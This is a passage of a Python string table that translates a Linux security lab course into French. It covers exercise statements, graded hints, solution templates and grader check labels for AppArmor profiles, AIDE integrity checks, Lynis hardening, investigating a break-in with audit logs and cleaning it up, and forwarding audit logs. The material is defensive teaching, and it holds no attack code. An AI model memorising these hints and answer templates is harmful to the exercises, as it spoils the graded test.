**Hint 1.** Follow the five steps of section @@ref:profile@@. The service must have done everything once under the profile in
*complain* mode, before you read the log: the page, a document, a note (written, then read), a summary.
""": """
**Indice 1.** Suivez les cinq étapes de la section @@ref:profile@@. Le service doit avoir tout fait une fois sous le profil en mode
*complain*, avant que vous lisiez le journal : la page, un document, une note (écrite, puis lue), un résumé.
""",
    """
**Hint 2.**

- Read `{helper}` (`cat`): it is a shell script; its shell and each tool it runs need a rule with `ix`, the script itself `rix`.
- The abstractions `base` and `python` spare you some thirty rules.
- Documents may be in directories below: `**`, not `*`.
- With `aa-logprof`, refuse what the attacks did, if you tried them in *complain* mode, and every `include` but those two.
- After a change: `apparmor_parser -r FILE`, then `systemctl restart {name}`. `cat /proc/$(pidof -x {name})/attr/current` must
  say `enforce`.
""": """
**Indice 2.**

- Lisez `{helper}` (`cat`) : c'est un script shell ; son shell et chaque outil qu'il lance ont besoin d'une règle avec `ix`, le
  script lui-même de `rix`.
- Les abstractions `base` et `python` vous épargnent une trentaine de règles.
- Les documents peuvent être dans des sous-répertoires : `**`, pas `*`.
- Avec `aa-logprof`, refusez ce que les attaques ont fait, si vous les avez essayées en mode *complain*, et tous les `include` sauf
  ces deux-là.
- Après une modification : `apparmor_parser -r FICHIER`, puis `systemctl restart {name}`.
  `cat /proc/$(pidof -x {name})/attr/current` doit dire `enforce`.
""",
    """
**Hint 3.** These rules are those of the files; the network, the two abstractions, the shell and the tools are left to you:

```
  {program} r,
  {conf} r,
  {pages}/** r,
  {documents}/** r,
  owner {notes}/* rw,
  owner {log} w,
  {helper} rix,
```
""": """
**Indice 3.** Ces règles sont celles des fichiers ; le réseau, les deux abstractions, le shell et les outils restent à votre charge :

```
  {program} r,
  {conf} r,
  {pages}/** r,
  {documents}/** r,
  owner {notes}/* rw,
  owner {log} w,
  {helper} rix,
```
""",
    """
**Solution.** `{file}`:

```
{profile}
```

Then:

```
apparmor_parser -r {file}
systemctl enable --now apparmor
systemctl restart {name}
```

The settings belong to the account of the service: without a profile, `POST /note` can change them. With this one, `{conf}` can
only be read.
""": """
**Solution.** `{file}` :

```
{profile}
```

Puis :

```
apparmor_parser -r {file}
systemctl enable --now apparmor
systemctl restart {name}
```

Les réglages appartiennent au compte du service : sans profil, `POST /note` peut les modifier. Avec celui-ci, `{conf}` ne peut être
que lu.
""",
    "the service answers, confined by a profile in enforce mode": "le service répond, confiné par un profil en mode enforce",
    "confined, it still sends its page and its documents": "confiné, il envoie toujours sa page et ses documents",
    "confined, it still writes and reads its notes": "confiné, il écrit et lit toujours ses notes",
    "confined, it still runs its helper program": "confiné, il lance toujours son programme auxiliaire",
    "confined, it still writes its log": "confiné, il écrit toujours son journal",
    "the files of others cannot be read through it": "les fichiers des autres ne peuvent pas être lus à travers lui",
    "nothing can be written elsewhere through it": "rien ne peut être écrit ailleurs à travers lui",
    "its own settings cannot be changed through it": "ses propres réglages ne peuvent pas être modifiés à travers lui",
    "no other program can be run through it": "aucun autre programme ne peut être lancé à travers lui",
    "the profile is loaded at each boot, in enforce mode": "le profil est chargé à chaque démarrage, en mode enforce",
    "Part 3 - Which files changed": "Partie 3 - Quels fichiers ont changé",
    "A reference that nobody can falsify": "Une référence que personne ne peut falsifier",
    """
Section @@ref:aide@@. On `integrity`, `{conf}` says where the reference is read and written, and nothing else. Complete it, to watch
the owner, the group, the rights, the size and the **content** (a hash) of all that is in:

- `/usr/local/bin`, the programs of the house;
- `/etc/{shop}`, the settings of the shop;
- `/srv/{site}`, the web site, but **not** `{cache}` nor `{sessions}`, which change all the time.

Then:

1. make the reference and put it in its place, `{reference}`;
2. put a copy on the machine `vault`, as `{copy}`: `admin` may write there.

A check just after that must find nothing.
""": """
Section @@ref:aide@@. Sur `integrity`, `{conf}` dit où la référence est lue et écrite, et rien d'autre. Complétez-le, pour
surveiller le propriétaire, le groupe, les droits, la taille et le **contenu** (une empreinte) de tout ce qui se trouve dans :

- `/usr/local/bin`, les programmes maison ;
- `/etc/{shop}`, les réglages de la boutique ;
- `/srv/{site}`, le site web, mais **pas** `{cache}` ni `{sessions}`, qui changent tout le temps.

Ensuite :

1. faites la référence et mettez-la à sa place, `{reference}` ;
2. mettez-en une copie sur la machine `vault`, sous le nom `{copy}` : `admin` peut y écrire.

Une vérification faite juste après ne doit rien trouver.
""",
    """
**Hint 1.** Section @@ref:aide@@ has a whole configuration, and the three commands: check the configuration, make the reference, compare.
`--init` does not write in the place where the check reads.
""": """
**Indice 1.** La section @@ref:aide@@ a une configuration entière, et les trois commandes : vérifier la configuration, faire la
référence, comparer. `--init` n'écrit pas là où la vérification lit.
""",
    """
**Hint 2.**

- One group of attributes with a name of yours, three lines with a path and this name, two lines that begin with `!`.
- `aide --config {conf} --config-check` says nothing when all is well.
- `mv {reference}.new {reference}`.
- The reference is readable by root alone. From a shell of root, `scp` needs the key of `admin`: see the first question.
""": """
**Indice 2.**

- Un groupe d'attributs avec un nom à vous, trois lignes avec un chemin et ce nom, deux lignes qui commencent par `!`.
- `aide --config {conf} --config-check` ne dit rien quand tout va bien.
- `mv {reference}.new {reference}`.
- Seul root peut lire la référence. Depuis un shell root, `scp` a besoin de la clé d'`admin` : voyez la première question.
""",
    """
**Hint 3.** To add at the end of `{conf}` (the line for `/etc/{shop}` is left to you):

```
Full = p+u+g+s+m+sha256
/usr/local/bin Full
/srv/{site} Full
!{cache}
!{sessions}
```

and the copy, as root:

```
scp -i {key} {reference} admin@vault:{copy}
```
""": """
**Indice 3.** À ajouter à la fin de `{conf}` (la ligne de `/etc/{shop}` reste à votre charge) :

```
Full = p+u+g+s+m+sha256
/usr/local/bin Full
/srv/{site} Full
!{cache}
!{sessions}
```

et la copie, en tant que root :

```
scp -i {key} {reference} admin@vault:{copy}
```
""",
    """
**Solution.** `{conf}`:

```
{text}
```

Then, as root:

```
{commands}
```
""": """
**Solution.** `{conf}` :

```
{text}
```

Puis, en tant que root :

```
{commands}
```
""",
    "the programs are in the reference, with a hash": "les programmes sont dans la référence, avec une empreinte",
    "the settings of the shop are in the reference, with a hash": "les réglages de la boutique sont dans la référence, avec une empreinte",
    "the pages of the site are in the reference, with a hash": "les pages du site sont dans la référence, avec une empreinte",
    "what changes all the time is left out": "ce qui change tout le temps est écarté",
    "a sound copy of the reference is on vault": "une bonne copie de la référence est sur vault",
    "A week later": "Une semaine plus tard",
    """
Your copy is on `vault`? Apply the state *Part 3: play a week on integrity*. The file `{news}` then tells what a colleague did (or why the
week did not begin). Somebody else was there too, who became root, and who knows AIDE.

1. Compare the machine with a reference you can trust, and find what this person did.
2. Repair: `vault` has the programs of the house as they were delivered, in `{originals}`. Keep the change of your colleague.
3. Make a new reference, which accepts the machine as it is now, and put its copy on `vault` again.
""": """
Votre copie est sur `vault` ? Appliquez l'état *Partie 3 : jouer une semaine sur integrity*. Le fichier `{news}` dit alors ce qu'un
collègue a fait (ou pourquoi la semaine n'a pas commencé). Quelqu'un d'autre est passé aussi : cette personne est devenue root,
et connaît AIDE.

1. Comparez la machine à une référence digne de confiance, et trouvez ce que cette personne a fait.
2. Réparez : `vault` conserve les programmes maison tels qu'ils ont été livrés, dans `{originals}`. Gardez la modification de votre
   collègue.
3. Faites une nouvelle référence, qui accepte la machine telle qu'elle est maintenant, et remettez-en une copie sur `vault`.
""",
    """
**Hint 1.** Compare two checks: one with the reference of the machine, one with that of `vault`. Which one tells the truth, and
why? The end of section @@ref:aide@@ explains it.
""": """
**Indice 1.** Comparez deux vérifications : l'une avec la référence de la machine, l'autre avec celle de `vault`. Laquelle dit la
vérité, et pourquoi ? La fin de la section @@ref:aide@@ l'explique.
""",
    """
**Hint 2.**

- Bring the copy back under another name, for instance `/root/trusted.db`, and make a copy of the configuration whose `database_in`
  names it. Then `aide --config THE_COPY --check`.
- Three files differ. The note of your colleague explains one.
- The date and the size of a program prove nothing; its hash does. In the rights, look at the letter `s`.
- `cat` over the file keeps its rights, `cp` too; check with `ls -l`.
""": """
**Indice 2.**

- Rapportez la copie sous un autre nom, par exemple `/root/trusted.db`, et faites une copie de la configuration dont `database_in`
  nomme ce fichier. Puis `aide --config LA_COPIE --check`.
- Trois fichiers diffèrent. Le mot de votre collègue en explique un.
- La date et la taille d'un programme ne prouvent rien ; son empreinte, si. Dans les droits, regardez la lettre `s`.
- `cat` par-dessus le fichier conserve ses droits, `cp` aussi ; vérifiez avec `ls -l`.
""",
    """
**Hint 3.** As root:

```
scp -i {key} admin@vault:{copy} /root/trusted.db
sed 's,^database_in=.*,database_in=file:/root/trusted.db,' {conf} > /root/trusted.conf
aide --config /root/trusted.conf --check
```

One program has another content: take it again from `vault`. One has the setuid bit: `chmod 755`.
""": """
**Indice 3.** En tant que root :

```
scp -i {key} admin@vault:{copy} /root/trusted.db
sed 's,^database_in=.*,database_in=file:/root/trusted.db,' {conf} > /root/trusted.conf
aide --config /root/trusted.conf --check
```

Un programme a un autre contenu : reprenez-le sur `vault`. Un autre a le bit setuid : `chmod 755`.
""",
    """
**Solution.** The check with the local reference finds nothing (or nothing but what you left in): it was made again after the changes. With the copy of
`vault`: `{changed}` has another content (same size, same date), `{setuid}` got the setuid bit, and `/etc/{shop}/{shop}.conf` is the
change of the colleague.

```
{repair}
```
""": """
**Solution.** La vérification avec la référence locale ne trouve rien (ou seulement ce que vous n'avez pas écarté) : cette référence
a été refaite après les changements. Avec la copie de `vault` : `{changed}` a un autre contenu (même taille, même date), `{setuid}`
a reçu le bit setuid, et `/etc/{shop}/{shop}.conf` est la modification du collègue.

```
{repair}
```
""",
    """
**Questions.**

- Which program has another content (its full path)? @@{changed:[^ ]+}@@
- Which file got a right that it should not have (its full path)? @@{setuid:[^ ]+}@@
""": """
**Questions.**

- Quel programme a un autre contenu (son chemin complet) ? @@{changed:[^ ]+}@@
- Quel fichier a reçu un droit qu'il ne devrait pas avoir (son chemin complet) ? @@{setuid:[^ ]+}@@
""",
    "the program that was replaced": "le programme qui a été remplacé",
    "the file that got a dangerous right": "le fichier qui a reçu un droit dangereux",
    "both are repaired, the change of the colleague is kept": "les deux sont réparés, la modification du collègue est conservée",
    "a new reference, the same on both machines, accepts the repaired machine": "une nouvelle référence, la même sur les deux machines, accepte la machine réparée",
    "Part 4 - The settings of a machine": "Partie 4 - Les réglages d'une machine",
    "Four findings to repair, two to leave out": "Quatre constats à corriger, deux à écarter",
    """
Section @@ref:lynis@@. Run `lynis audit system --quick` on `posture` as root (two to three minutes), and read the end of what it
prints. The security policy of the house was compared with it. These four findings must be repaired, **as the policy says**:

| test | the policy |
|------|------------|
""": """
Section @@ref:lynis@@. Lancez `lynis audit system --quick` sur `posture` en tant que root (deux à trois minutes), et lisez la fin de
ce qu'il affiche. Ce rapport a été comparé à la politique de sécurité de la maison. Ces quatre constats doivent être corrigés, **comme la
politique le dit** :

| test | la politique |
|------|--------------|
""",
    """
Two tests do not apply to this machine: `{first}` and `{second}`. Leave them out of the next reports with the profile
`/etc/lynis/custom.prf`; leave the settings they speak of as they are.

You may ignore the other suggestions. Do not follow `SSH-7408`: the lab needs `sshd` as it is.
""": """
Deux tests ne s'appliquent pas à cette machine : `{first}` et `{second}`. Écartez-les des prochains rapports avec le profil
`/etc/lynis/custom.prf` ; laissez les réglages dont ils parlent comme ils sont.

Vous pouvez ignorer les autres suggestions. Ne suivez pas `SSH-7408` : le TP a besoin de `sshd` tel qu'il est.
""",
    """
**Hint 1.** `lynis show details TEST` says what a test looked at. After a repair, run this test alone (`--tests`, one second)
rather than the whole audit. Lynis only suggests a value: that of the policy counts.
""": """
**Indice 1.** `lynis show details TEST` dit ce qu'un test a regardé. Après une correction, lancez ce test seul (`--tests`, une
seconde) plutôt que l'audit complet. Lynis ne fait que suggérer une valeur : c'est celle de la politique qui compte.
""",
    """
**Hint 2.**

- A setting that is there already is changed in its place: a second line further down is easily forgotten. One that is not in the
  file is added at its end.
- A setting of the running kernel and a setting of the next boot are two things (section @@ref:lynis@@).
- The files of `/etc/sysctl.d` and `/etc/modprobe.d` are read only if their names end with `.conf`.
- For a service: `systemctl enable --now NAME`.
- Prove it: `su - admin -c umask`, `sysctl NAME`, `ls -ld FILE`, `systemctl is-enabled NAME`.
""": """
**Indice 2.**

- Un réglage déjà présent se modifie à sa place : une seconde ligne plus bas s'oublie facilement. Un réglage absent du fichier
  s'ajoute à la fin.
- Un réglage du noyau en marche et un réglage du démarrage suivant sont deux choses différentes (section @@ref:lynis@@).
- Les fichiers de `/etc/sysctl.d` et de `/etc/modprobe.d` ne sont lus que si leur nom se termine par `.conf`.
- Pour un service : `systemctl enable --now NOM`.
- Prouvez-le : `su - admin -c umask`, `sysctl NOM`, `ls -ld FICHIER`, `systemctl is-enabled NOM`.
""",
    """
**Hint 3.** `/etc/lynis/custom.prf`:

```
skip-test={first}
skip-test={second}
```

and the first finding of the table, `{test}`:

```
{commands}
```
""": """
**Indice 3.** `/etc/lynis/custom.prf` :

```
skip-test={first}
skip-test={second}
```

et le premier constat du tableau, `{test}` :

```
{commands}
```
""",
    """
**Solution.**

```
{commands}
```

About the umask: `pam_umask` makes 007 of `UMASK 027` for an account whose group has its name. Hence the line in `/etc/profile.d`; the
option `nousergroups` of `pam_umask.so` in `/etc/pam.d/common-session` does it too.
""": """
**Solution.** Un constat après l'autre, puis les deux tests écartés :

```
{commands}
```

À propos du umask : `pam_umask` fait 007 de `UMASK 027` pour un compte dont le groupe porte le même nom. D'où la ligne dans
`/etc/profile.d` ; l'option `nousergroups` de `pam_umask.so` dans `/etc/pam.d/common-session` convient aussi.
""",
    "the finding {test} is repaired": "le constat {test} est corrigé",
    "the test {test} is left out of the next reports, and no finding of the table": "le test {test} est écarté des prochains rapports, et aucun constat du tableau ne l'est",
    "Part 5 - The night of an intrusion": "Partie 5 - La nuit d'une intrusion",
    "What happened that night": "Ce qui s'est passé cette nuit-là",
    """
Section @@ref:intrusion@@. `breach` was used by {people}. In the morning of {day}, AIDE reported changes that nobody
could explain. What was kept is in `{evidence}`, as copies:

- `aide-report.txt`: the report of the morning;
- `audit.log`: the audit log since 22:00 of the evening before (`ausearch -i -if {evidence}/audit.log ...`). The programs that people ran have
  the key `programs`; what was written in `/etc`, `/usr/local` and the `.ssh` directories has the key `files`.

That night, `{keeper}`, who administers the machine, worked late, and had good reasons for each change. The machine itself was
not touched since.
""": """
Section @@ref:intrusion@@. `breach` était utilisée par {people}. Le matin du {day}, AIDE a signalé des changements que personne ne
pouvait expliquer. Ce qui a été conservé est dans `{evidence}`, sous forme de copies :

- `aide-report.txt` : le rapport du matin ;
- `audit.log` : le journal d'audit depuis 22 h la veille au soir (`ausearch -i -if {evidence}/audit.log ...`). Les programmes
  lancés par des personnes ont la clé `programs` ; ce qui a été écrit dans `/etc`, `/usr/local` et les répertoires `.ssh` a la clé
  `files`.

Cette nuit-là, `{keeper}`, qui administre la machine, a travaillé tard, et avait de bonnes raisons pour chaque changement. Personne
n'a touché à la machine elle-même depuis.
""",
    """
**Hint 1.** Start from the report: which of the files are not the work of `{keeper}`? Section @@ref:intrusion@@ gives the way back, from a
file to an address. A login that failed proves nothing.
""": """
**Indice 1.** Partez du rapport : quels fichiers ne sont pas le travail de `{keeper}` ? La section @@ref:intrusion@@ donne le chemin
à remonter, d'un fichier à une adresse. Une connexion qui a échoué ne prouve rien.
""",
    """
**Hint 2.**

- `ausearch -i -if audit.log -k files` has few events; each tells `auid=`, `ses=` and the file.
- With the number of the session: `ausearch -i -if audit.log --session N` is the whole visit, from the login to the logout, in
  the order of time.
- The account has other sessions in the evening: they come from the addresses of the office.
- The program that gave root is the one that started the shell with `euid=root`; `sudo` only did as it was told.
""": """
**Indice 2.**

- `ausearch -i -if audit.log -k files` a peu d'événements ; chacun donne `auid=`, `ses=` et le fichier.
- Avec le numéro de la session, `ausearch -i -if audit.log --session N` est la visite entière, de la connexion à la déconnexion,
  dans l'ordre du temps.
- Le compte a d'autres sessions dans la soirée : elles viennent des adresses du bureau.
- Le programme qui a donné root est celui qui a lancé le shell avec `euid=root` ; `sudo` n'a fait que ce qu'on lui demandait.
""",
    """
**Hint 3.** The program that was installed is in `/usr/local/sbin`, and it is not `{tool}`, which is the work of `{keeper}`:

```
ausearch -i -if {evidence}/audit.log -k files -x install | grep -E 'SYSCALL|PATH'
```

Its event has the number of the session. In that session, look at the lines `type=EXECVE` in their order: the last command before
`/bin/sh` answers the third question, the first event with the key `files` the fourth one.
""": """
**Indice 3.** Le programme installé est dans `/usr/local/sbin`, et ce n'est pas `{tool}`, qui est le travail de `{keeper}` :

```
ausearch -i -if {evidence}/audit.log -k files -x install | grep -E 'SYSCALL|PATH'
```

Son événement porte le numéro de la session. Dans cette session, regardez les lignes `type=EXECVE` dans leur ordre : la dernière
commande avant `/bin/sh` répond à la troisième question, le premier événement avec la clé `files` à la quatrième.
""",
    """
**Solution.** The account `{account}`, from `{address}`; root through `{way}`; the first file `{first}`; the program `{installed}`.
The failures from `{noise}` are noise. `{keeper}` changed `/etc/{conf}.conf` and installed `/usr/local/sbin/{tool}`.
""": """
**Solution.** Le compte `{account}`, depuis `{address}` ; root grâce à `{way}` ; le premier fichier `{first}` ; le programme
`{installed}`. Les échecs depuis `{noise}` sont du bruit. `{keeper}` a modifié `/etc/{conf}.conf` et installé
`/usr/local/sbin/{tool}`.
""",
    """
**Questions.**

- Which account was used by the intruder? @@{account:[a-z]+}@@
- From which address? @@{address:[0-9.]+}@@
- Which program gave them the rights of root (its full path; not `sudo`)? @@{way:[^ ]+}@@
- As root, which file did they change or create first, among those with the key `files` (its full path)? @@{first:[^ ]+}@@
- Which program did they install (its full path)? @@{installed:[^ ]+}@@
""": """
**Questions.**

- Quel compte l'intrus a-t-il utilisé ? @@{account:[a-z]+}@@
- Depuis quelle adresse ? @@{address:[0-9.]+}@@
- Quel programme lui a donné les droits de root (son chemin complet ; pas `sudo`) ? @@{way:[^ ]+}@@
- En tant que root, quel fichier a-t-il modifié ou créé en premier, parmi ceux qui ont la clé `files` (son chemin complet) ? @@{first:[^ ]+}@@
- Quel programme a-t-il installé (son chemin complet) ? @@{installed:[^ ]+}@@
""",
    "the account that was used": "le compte utilisé",
    "the address it came from": "l'adresse d'où il est venu",
    "the program that gave the rights of root": "le programme qui a donné les droits de root",
    "the first file that was changed": "le premier fichier modifié",
    "the program that was installed": "le programme installé",
    "Cleaning up": "Le nettoyage",
    """
Section @@ref:intrusion@@. On `breach`, the intruder can still come back. Clean the machine:

1. remove the program that they installed and what starts it, and stop it;
2. remove their key from the account where they put it;
3. close the way to root;
4. lock the account that they used (its password is known; its files belong to a colleague, keep them).

Everything else stays: the changes of `{keeper}`, the keys of the others, the accounts.
""": """
Section @@ref:intrusion@@. Sur `breach`, l'intrus peut encore revenir. Nettoyez la machine :

1. supprimez le programme qu'il a installé et ce qui le lance, et arrêtez-le ;
2. retirez sa clé du compte où il l'a mise ;
3. fermez le passage à root ;
4. verrouillez le compte qu'il a utilisé (son mot de passe est connu ; ses fichiers appartiennent à un collègue, gardez-les).

Gardez tout le reste : les changements de `{keeper}`, les clés des autres, les comptes.
""",
    """
**Hint 1.** The answers of the question above name the files. Take the report of AIDE and decide, for each line, whether it stays.
""": """
**Indice 1.** Les réponses de la question précédente nomment les fichiers. Prenez le rapport d'AIDE et décidez, pour chaque ligne, si
ce changement doit rester.
""",
    """
**Hint 2.**

- `systemctl disable --now NAME` first, then remove its file and the program, then `systemctl daemon-reload`.
- In `authorized_keys` there is one key per line. `ssh-keygen -lf FILE` shows them, `ausearch` who added a line.
- `sudo -l -U ACCOUNT` says what `sudo` allows, `find / -xdev -perm -4000` lists the setuid programs (`ls -l`: a recent one, in a place where
  Debian installs nothing).
- `usermod -L`.
""": """
**Indice 2.**

- `systemctl disable --now NOM` d'abord, puis supprimez son fichier et le programme, puis `systemctl daemon-reload`.
- Dans `authorized_keys`, il y a une clé par ligne. `ssh-keygen -lf FICHIER` les montre, `ausearch` dit qui a ajouté une ligne.
- `sudo -l -U COMPTE` dit ce que `sudo` permet, `find / -xdev -perm -4000` liste les programmes setuid (`ls -l` : l'un d'eux est
  récent, à un endroit où Debian n'installe rien).
- `usermod -L`.
""",
    """
**Hint 3.** The service is the one whose file is new in the report of AIDE. The key to remove is the last line of the
`authorized_keys` that changed that night; its comment lies, on purpose. The way to root is in `{place}`.
""": """
**Indice 3.** Le service est celui dont le fichier est nouveau dans le rapport d'AIDE. La clé à retirer est la dernière ligne du
fichier `authorized_keys` qui a changé cette nuit-là ; son commentaire ment, exprès. Le passage à root est dans `{place}`.
""",
    """
**Solution.**

```
{commands}
```
""": """
**Solution.** Sur `breach`, en tant que root :

```
{commands}
```
""",
    "the program is gone, and does not run": "le programme a disparu, et ne s'exécute plus",
    "nothing starts it any more": "plus rien ne le lance",
    "the key of the intruder is gone, that of the administrator is still there": "la clé de l'intrus a disparu, celle de l'administrateur est toujours là",
    "the way to root is closed": "le passage à root est fermé",
    "the account is locked": "le compte est verrouillé",
    "the machine is clean, and what the administrator did is still there": "la machine est propre, et ce que l'administrateur a fait est toujours là",
    "Part 6 - A profile that refuses too much": "Partie 6 - Un profil qui refuse trop",
    "A service stopped by its own profile": "Un service arrêté par son propre profil",
    """
Sections @@ref:apparmor@@ and @@ref:profile@@. On `refused`, the service `{name}` does the same work as that of part 2 (page,
documents, notes, summary; `{conf}` has its port and its directories). Its profile, `{profile}`, was written for an older version, on
another machine. Since then the service moved, and somebody added a line. **Three things** are wrong, and the service does not
do its work.

Repair the profile, without making it wider than the service needs:

- `GET /`, `GET /document?name={document}`, `GET /document?name={deep}`, the notes and `GET /summary?of={document}` must work;
- the profile stays in *enforce* mode, now and after a boot;
- the attacks of part 2 must still fail: `Ux`, `/** rw` or a profile removed are not repairs.
""": """
Sections @@ref:apparmor@@ et @@ref:profile@@. Sur `refused`, le service `{name}` fait le même travail que celui de la partie 2 (page,
documents, notes, résumé ; `{conf}` a son port et ses répertoires). Son profil, `{profile}`, a été écrit pour une version plus
ancienne, sur une autre machine. Depuis, le service a déménagé, et quelqu'un a ajouté une ligne. **Trois choses** sont fausses, et le
service ne fait pas son travail.

Réparez le profil, sans le rendre plus large que ce dont le service a besoin :

- `GET /`, `GET /document?name={document}`, `GET /document?name={deep}`, les notes et `GET /summary?of={document}` doivent
  fonctionner ;
- le profil reste en mode *enforce*, maintenant et après un démarrage ;
- les attaques de la partie 2 doivent toujours échouer : `Ux`, `/** rw` ou un profil supprimé ne sont pas des réparations.
""",
    """
**Hint 1.** A refusal is a line of `/var/log/audit/audit.log` with `apparmor="DENIED"`. Make the service do one thing, read the
last line, repair, load the profile again, start the service again, go on with the next one. A refusal without a line has its
reason too: section @@ref:apparmor@@.
""": """
**Indice 1.** Un refus est une ligne de `/var/log/audit/audit.log` avec `apparmor="DENIED"`. Faites faire une chose au service, lisez
la dernière ligne, réparez, rechargez le profil, redémarrez le service, passez à la suivante. Un refus sans ligne a lui aussi sa
raison : section @@ref:apparmor@@.
""",
    """
**Hint 2.**

- `systemctl status {name}` first: if it does not run, begin there. The line of the log may have `capname=` instead of `name=`.
- Compare the directories of `{conf}` with those of the profile.
- `*` and `**`; `r` and `rix` (section @@ref:apparmor@@).
- A rule allows what is refused all the same, and the log is silent? A `deny` wins, and the profile includes another file.
""": """
**Indice 2.**

- `systemctl status {name}` d'abord : si le service ne tourne pas, commencez par là. La ligne du journal peut avoir `capname=` à la
  place de `name=`.
- Comparez les répertoires de `{conf}` à ceux du profil.
- `*` et `**` ; `r` et `rix` (section @@ref:apparmor@@).
- Une règle autorise ce qui est pourtant refusé, et le journal est muet ? Un `deny` l'emporte, et le profil inclut un autre fichier.
""",
    """
**Hint 3.** On this machine:

{faults}
""": """
**Indice 3.** Sur cette machine :

{faults}
""",
    """
**Solution.** The faults of this project: {faults}. The whole profile, repaired:

```
{profile}
```

The file `/etc/apparmor.d/local/{local}` must hold no `deny`. Then `apparmor_parser -r {file}` and `systemctl restart {name}`.
""": """
**Solution.** Les pannes de ce projet : {faults}. Le profil entier, réparé :

```
{profile}
```

Le fichier `/etc/apparmor.d/local/{local}` ne doit contenir aucun `deny`. Puis `apparmor_parser -r {file}` et
`systemctl restart {name}`.
""",
    "everything works, the profile is still in enforce mode after a boot, and the attacks still fail": "tout fonctionne, le profil est toujours en mode enforce après un démarrage, et les attaques échouent toujours",
    "Bonus - The log somewhere else": "Bonus - Le journal ailleurs",
    "Bonus: the audit log on another machine": "Bonus : le journal d'audit sur une autre machine",
    """
Whoever becomes root on `audit` can erase its log. Send each event to `vault` as well, at the moment it is written:

1. on `vault`, `auditd` receives the events of other machines on the TCP port **{port}** (`tcp_listen_port` of `auditd.conf(5)`);
2. on `audit`, the plugin `au-remote` of `auditd` sends them there (`/etc/audit/plugins.d/au-remote.conf`, then
   `/etc/audit/audisp-remote.conf`).

Try it: `auditctl -m hello` on `audit`, then `ausearch -m USER -ts recent` on `vault`.
""": """
Celui qui devient root sur `audit` peut effacer son journal. Envoyez aussi chaque événement à `vault`, au moment où il est écrit :

1. sur `vault`, `auditd` reçoit les événements des autres machines sur le port TCP **{port}** (`tcp_listen_port` de
   `auditd.conf(5)`) ;
2. sur `audit`, le greffon `au-remote` d'`auditd` les y envoie (`/etc/audit/plugins.d/au-remote.conf`, puis
   `/etc/audit/audisp-remote.conf`).

Essayez : `auditctl -m hello` sur `audit`, puis `ausearch -m USER -ts recent` sur `vault`.
""",
    """
**Hint 1.** One setting on `vault`; on `audit`, one to switch the plugin on, and two to say where to send. `systemctl restart auditd` on both.
""": """
**Indice 1.** Un réglage sur `vault` ; sur `audit`, un pour activer le greffon, et deux pour dire où envoyer. `systemctl restart auditd`
sur les deux.
""",
    """
**Hint 2.** On `vault`, `ss -ltn` must show the port. On `audit`, `journalctl -u auditd` and `systemctl status auditd` tell whether the
plugin is connected. The plugin tries when `auditd` starts: `vault` first.
""": """
**Indice 2.** Sur `vault`, `ss -ltn` doit montrer le port. Sur `audit`, `journalctl -u auditd` et `systemctl status auditd` disent si
le greffon est connecté. Il essaie quand `auditd` démarre : `vault` d'abord.
""",
    """
**Hint 3.** On `audit`: `active = yes` in the first file, `remote_server = vault` and `port = {port}` in the second one. On `vault`,
the line `tcp_listen_port` is in `/etc/audit/auditd.conf`, in a comment.
""": """
**Indice 3.** Sur `audit` : `active = yes` dans le premier fichier, `remote_server = vault` et `port = {port}` dans le second. Sur
`vault`, la ligne `tcp_listen_port` est dans `/etc/audit/auditd.conf`, en commentaire.
""",
    """
**Solution.** On `vault`:

```
{vault}
```

On `audit`:

```
{audit}
```
""": """
**Solution.** Sur `vault` :

```
{vault}
```

Sur `audit` :

```
{audit}
```
""",
    "auditd of vault listens on the port": "sur vault, auditd écoute sur le port",
    "an event of audit is in the log of vault a moment later": "un événement de la machine audit est dans le journal de vault un instant plus tard",
    "Bonus - A check every night": "Bonus - Une vérification chaque nuit",
    "Bonus: a check every night": "Bonus : une vérification chaque nuit",
    """
After part 3. On `integrity`, a timer of systemd, `{timer}.timer`, starts every night at **{at}** the service `{timer}.service`, which:

1. brings the reference of `vault` (`{copy}`), without keeping it: it is brought again at each check;
2. compares the machine with this one, not with the reference of the machine;
3. writes the report of AIDE in `{log}`, in place of that of the night before.

The evaluation starts the service itself, and looks at the report.
""": """
Après la partie 3. Sur `integrity`, un timer de systemd, `{timer}.timer`, lance chaque nuit à **{at}** le service `{timer}.service`,
qui :

1. rapporte la référence de `vault` (`{copy}`), sans la conserver : elle est rapportée de nouveau à chaque vérification ;
2. compare la machine à cette référence, pas à celle de la machine ;
3. écrit le rapport d'AIDE dans `{log}`, à la place de celui de la nuit précédente.

L'évaluation lance elle-même le service, et regarde le rapport.
""",
    """
**Hint 1.** A script, a `.service` file with `Type=oneshot` that runs it, a `.timer` file with the time. The two units have the same name, so
the timer needs no more to find its service. The commands of the script are those of part 3.
""": """
**Indice 1.** Un script, un fichier `.service` avec `Type=oneshot` qui le lance, un fichier `.timer` avec l'heure. Les deux unités ont
le même nom : le timer n'a besoin de rien d'autre pour trouver son service. Les commandes du script sont celles de la partie 3.
""",
    """
**Hint 2.**

- In the script: `scp` with the key of `admin`, a copy of the configuration whose `database_in` names what was brought (`sed`), the check.
- `OnCalendar=*-*-* HH:MM:SS`; `systemd-analyze calendar '...'` tells the next time.
- `systemctl daemon-reload`, then **enable the timer**, not the service: `systemctl enable --now {timer}.timer`.
""": """
**Indice 2.**

- Dans le script : `scp` avec la clé d'`admin`, une copie de la configuration dont `database_in` nomme ce qui a été rapporté (`sed`),
  la vérification.
- `OnCalendar=*-*-* HH:MM:SS` ; `systemd-analyze calendar '...'` donne la prochaine échéance.
- `systemctl daemon-reload`, puis **activez le timer**, pas le service : `systemctl enable --now {timer}.timer`.
""",
    """
**Hint 3.** The timer:

```
[Timer]
OnCalendar=*-*-* {at}:00

[Install]
WantedBy=timers.target
```

and the middle of the script, where `$t` is a directory made by `mktemp -d`:

```
sed "s,^database_in=.*,database_in=file:$t/aide.db," {conf} > $t/aide.conf
aide --config $t/aide.conf --check > {log}
```
""": """
**Indice 3.** Le timer :

```
[Timer]
OnCalendar=*-*-* {at}:00

[Install]
WantedBy=timers.target
```

et le milieu du script, où `$t` est un répertoire créé par `mktemp -d` :

```
sed "s,^database_in=.*,database_in=file:$t/aide.db," {conf} > $t/aide.conf
aide --config $t/aide.conf --check > {log}
```
""",
    """
**Solution.** Three files, and the timer enabled:

```
{commands}
```
""": """
**Solution.** Trois fichiers, et le timer activé :

```
{commands}
```
""",
    "the timer starts at each boot, for this time": "le timer est activé à chaque démarrage, pour cette heure",
    "the check brings the reference of vault, uses it, and leaves its report": "la vérification rapporte la référence de vault, l'utilise, et laisse son rapport",
    "Bonus - A smaller cage inside the cage": "Bonus - Une cage plus petite dans la cage",
